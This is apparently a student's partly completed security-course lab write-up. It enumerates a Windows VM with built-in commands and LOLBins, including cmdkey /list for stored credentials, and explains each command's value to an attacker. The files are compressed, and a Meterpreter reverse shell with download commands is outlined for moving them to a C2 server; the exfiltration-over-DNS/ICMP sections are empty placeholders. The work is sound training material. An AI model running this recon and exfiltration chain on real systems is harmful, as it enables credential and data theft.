# SEC335 Lab: Data Staging and Exfiltration

## Task 1: Enumeration (30 pts)

### Environment Setup

Confirm access to the Windows 10 VM as `champuser` and create the working directory for output files.

```powershell
mkdir C:\temp
```
<img width="667" height="478" alt="image" src="https://github.com/user-attachments/assets/d191adf4-0fed-4ca2-a025-8e41f7c16dd4" />

### Enumeration Script

Save all 12 commands to a single script (`.bat` or `.ps1`) that redirects each command's output to its own file in `C:\temp\`.

```powershell
whoami /all > C:\temp\01_user_groups_privileges.txt 2>&1

tasklist > C:\temp\02_running_processes.txt 2>&1

netstat -ano > C:\temp\03_network_connections.txt 2>&1

sc.exe query > C:\temp\04_running_services.txt 2>&1

net.exe user > C:\temp\05_local_users.txt 2>&1

net.exe localgroup > C:\temp\06_local_groups.txt 2>&1

net.exe localgroup Administrators > C:\temp\07_administrators.txt 2>&1

ipconfig /all > C:\temp\08_network_configuration.txt 2>&1

netsh advfirewall show allprofiles > C:\temp\09_firewall_policies.txt 2>&1

arp -a > C:\temp\10_arp_table.txt 2>&1

net.exe session > C:\temp\11_smb_sessions.txt 2>&1

systeminfo > C:\temp\12_system_information.txt 2>&1
```
<img width="686" height="474" alt="image" src="https://github.com/user-attachments/assets/0ce42894-52df-44a2-90a0-a22c912aeb6f" />

Run the script as `champuser` and confirm the output files were created.

```powershell
dir C:\temp
```
<img width="797" height="385" alt="image" src="https://github.com/user-attachments/assets/9d33c8ec-26ae-4afb-8280-43dad769ef14" />

### Command 1 — Current user, groups, and privileges

```powershell
whoami /all > C:\temp\01_user_groups_privileges.txt 2>&1
```
<img width="952" height="569" alt="image" src="https://github.com/user-attachments/assets/74510367-5502-47dc-ba02-3401a664cdf2" />

### Command 2 — Running processes

```powershell
tasklist > C:\temp\02_running_processes.txt 2>&1
```
<img width="695" height="626" alt="image" src="https://github.com/user-attachments/assets/08dc555b-8dcb-4c42-b12d-dcd625d78bfa" />

### Command 3 — Open network sockets and connections

```powershell
netstat -ano > C:\temp\03_network_connections.txt 2>&1
```
<img width="592" height="698" alt="image" src="https://github.com/user-attachments/assets/c182e1b8-cc12-45e8-9683-10159492924a" />

### Command 4 — Running services

```powershell
sc.exe query > C:\temp\04_running_services.txt 2>&1
```
<img width="561" height="488" alt="image" src="https://github.com/user-attachments/assets/747443e7-1657-46b2-a42a-b6b852c5254e" />

### Command 5 — All local user accounts

```powershell
net.exe user > C:\temp\05_local_users.txt 2>&1
```
<img width="583" height="209" alt="image" src="https://github.com/user-attachments/assets/18594051-512d-4202-9200-32b8f5b44f76" />

### Command 6 — All local groups

```powershell
net.exe localgroup > C:\temp\06_local_groups.txt 2>&1
```
<img width="339" height="510" alt="image" src="https://github.com/user-attachments/assets/14259512-515c-4b29-8e61-96546510e476" />
### Command 7 — Users in the Administrators group

```powershell
net.exe localgroup Administrators > C:\temp\07_administrators.txt 2>&1
```
<img width="746" height="280" alt="image" src="https://github.com/user-attachments/assets/fed8c2f7-9f84-49f7-884a-3ac58b04c977" />

### Command 8 — Network configuration (IP, gateway, DNS)

```powershell
ipconfig /all > C:\temp\08_network_configuration.txt 2>&1
```
<img width="600" height="441" alt="image" src="https://github.com/user-attachments/assets/9bedb4ca-8223-4a5d-9ba2-9128f16cc905" />

### Command 9 — Firewall policies

```powershell
netsh advfirewall show allprofiles > C:\temp\09_firewall_policies.txt 2>&1
```
<img width="675" height="507" alt="image" src="https://github.com/user-attachments/assets/f9631d85-3b03-4933-aefd-57fb43634df1" />

### Command 10 — ARP table

```powershell
arp -a > C:\temp\10_arp_table.txt 2>&1
```
<img width="518" height="527" alt="image" src="https://github.com/user-attachments/assets/11467bcc-adfc-4c20-8e5e-0b95d8ca924f" />

### Command 11 — SMB sessions

```powershell
net.exe session > C:\temp\11_smb_sessions.txt 2>&1
```
<img width="317" height="108" alt="image" src="https://github.com/user-attachments/assets/e0199502-e7e2-4259-9384-3b9127651216" />

### Command 12 — System information

```powershell
systeminfo > C:\temp\12_system_information.txt 2>&1
```
<img width="592" height="534" alt="image" src="https://github.com/user-attachments/assets/f15140d6-54ac-4274-aaba-ee36c6fba886" />

### Additional LOLBin Research (5 commands)

For each: command + flags, what it gathers, why an attacker wants it.

**1.** 
- LOLBin: `cmdkey`
- Command: `cmdkey /list > C:\temp\13_cmdkey_credentials.txt 2>&1`
- Information gathered: Stored Windows credentials, domain accounts, and saved network passwords stored in the Windows Credential Manager
- Attacker value: Identifies cached credentials and generic target servers that can be reused for privilege escalation or lateral movement without triggering password spray alerts.

**2.** 
- LOLBin: `wmic`
- Command: `wmic qfe list brief > C:\temp\14_installed_patches.txt 2>&1`
- Information gathered: Installed Quick Fix Engineering (QFE) Windows updates, hotfixes, and patch dates
- Attacker value: Reveals missing security updates and patch levels to target known privilege escalation vulnerabilities (e.g., specific kernel exploits).

**3.** 
- LOLBin: `nltest`
- Command: `nltest /dclist: > C:\temp\15_domain_controllers.txt 2>&1`
- Information gathered: List of active Domain Controllers across the Active Directory domain environment
- Attacker value: Highlights key Active Directory infrastructure targets for Kerberoasting, AS-REP roasting, or domain controller targeting.

**4.** 
- LOLBin: `driverquery`
- Command: `driverquery /v > C:\temp\16_installed_drivers.txt 2>&1`
- Information gathered: Installed device drivers, display names, driver types, and running status
- Attacker value: Identifies third-party kernel drivers vulnerable to Bring Your Own Vulnerable Driver (BYOVD) attacks or security software drivers (EDR/AV) that need to be bypassed.

**5.** 
- LOLBin: `reg`
- Command: `reg query HKCU\Software\Microsoft\Windows\CurrentVersion\Run > C:\temp\17_user_startup.txt 2>&1`
- Information gathered: Registry keys configured to automatically run applications upon user logon
- Attacker value: Discovers current persistence mechanisms on the machine and identifies potential binary hijacking or permission weak points in existing startup tasks.


### Compression — All 4 Tools

Compress all Task 1 output files into one archive using each tool below, with a screenshot of each run.

**7-Zip (command-line)**

```powershell
& "C:\Program Files\7-Zip\7z.exe" a C:\temp\enum_stage1.7z C:\temp\*.txt
```
<img width="719" height="224" alt="image" src="https://github.com/user-attachments/assets/7e79438d-2aae-42a7-8a02-3fa93ba4b10b" />

**tar (native Windows)**

```powershell
tar -czvf C:\temp\enum_stage2.tar.gz -C C:\temp\ 01_user_groups_privileges.txt 02_running_processes.txt 03_network_connections.txt 04_running_services.txt 05_local_users.txt 06_local_groups.txt 07_administrators.txt 08_network_configuration.txt 09_firewall_policies.txt 10_arp_table.txt 11_smb_sessions.txt 12_system_information.txt
```
<img width="XXX" height="XXX" alt="tar archive creation" src="" />

**PowerShell Compress-Archive**

```powershell
Compress-Archive -Path C:\temp\*.txt -DestinationPath C:\temp\enum_stage3.zip
```
<img width="XXX" height="XXX" alt="Compress-Archive output" src="" />

**makecab**

```powershell
makecab /D CabinetName1=enum_stage4.cab /D DiskDirectoryTemplate=C:\temp\ C:\temp\01_user_groups_privileges.txt C:\temp\enum_stage4.cab
```
<img width="XXX" height="XXX" alt="makecab output" src="" />

Confirm all four archives exist in `C:\temp\`.

```powershell
dir C:\temp\*.7z, C:\temp\*.tar, C:\temp\*.zip, C:\temp\*.cab
```
<img width="XXX" height="XXX" alt="all four archives listed" src="" />

---

## Task 2: Exfiltration via C2 Channel (30 pts)

### Part A: Reverse Shell Setup (10 pts)

Generate a Meterpreter payload for the Windows VM on a non-default port (not 4444).

```bash
msfvenom ...
```
<img width="XXX" height="XXX" alt="msfvenom payload generation" src="" />

Start the listener on the Kali/C2 server.

```bash
msfconsole -x "..."
```
<img width="XXX" height="XXX" alt="listener started" src="" />

Run the payload on the Windows VM and confirm the Meterpreter session opens.

<img width="XXX" height="XXX" alt="Meterpreter session established" src="" />

### Part B: File Exfiltration (20 pts)

Download each archive from `C:\temp\` to the C2 server using Meterpreter's `download` command.

```
meterpreter > download C:\\temp\\archive1.7z /root/loot/
meterpreter > download C:\\temp\\archive2.tar /root/loot/
meterpreter > download C:\\temp\\archive3.zip /root/loot/
meterpreter > download C:\\temp\\archive4.cab /root/loot/
```
<img width="XXX" height="XXX" alt="successful download of each archive" src="" />

Verify each file transferred completely and check sizes on the Kali side.

```bash
ls -la /root/loot/
```
<img width="XXX" height="XXX" alt="ls -la showing transferred files with correct sizes" src="" />

---

## Task 3: Archive Decompression and Verification (20 pts)

Decompress each archive on the Kali/C2 server.

```bash
# decompression command for archive 1 (7z)
# decompression command for archive 2 (tar)
# decompression command for archive 3 (zip)
# decompression command for archive 4 (cab)
```
<img width="XXX" height="XXX" alt="decompression commands running" src="" />

Open one file from each decompressed archive and verify contents match the original output.

```bash
cat /root/loot/extracted1/<file>
cat /root/loot/extracted2/<file>
cat /root/loot/extracted3/<file>
cat /root/loot/extracted4/<file>
```
<img width="XXX" height="XXX" alt="verified file contents match original" src="" />

> Note: This section also requires a **video** submission showing each decompression command running, the extracted files, and one file from each archive opened and readable. Link it here.

**Video link:** `[insert link]`

### Questions to Answer

**Which archive format produced the smallest file?**
[Answer with file size comparison]

**Which compression tool was easiest to use?**
[Answer]

---

## Task 4: Non-Standard Protocol Exfiltration (20 pts)

### Method 1: [ICMP / DNS / SMTP — choose one]

Brief description of the tool/technique used.

```bash
# setup and exfiltration commands
```
<img width="XXX" height="XXX" alt="method 1 exfiltration in progress" src="" />

> Video required: exfiltration method working. **Video link:** `[insert link]`

Decompress the exfiltrated archive on Kali and verify contents.

```bash
# decompression + cat command
```
<img width="XXX" height="XXX" alt="method 1 archive verified readable" src="" />

### Method 2: [ICMP / DNS / SMTP — choose the other]

Brief description of the tool/technique used.

```bash
# setup and exfiltration commands
```
<img width="XXX" height="XXX" alt="method 2 exfiltration in progress" src="" />

> Video required: exfiltration method working. **Video link:** `[insert link]`

Decompress the exfiltrated archive on Kali and verify contents.

```bash
# decompression + cat command
```
<img width="XXX" height="XXX" alt="method 2 archive verified readable" src="" />

---

## Reflection

**1. What did you like the most about this exercise?**
[Answer]

**2. What did you like the least about this exercise?**
[Answer]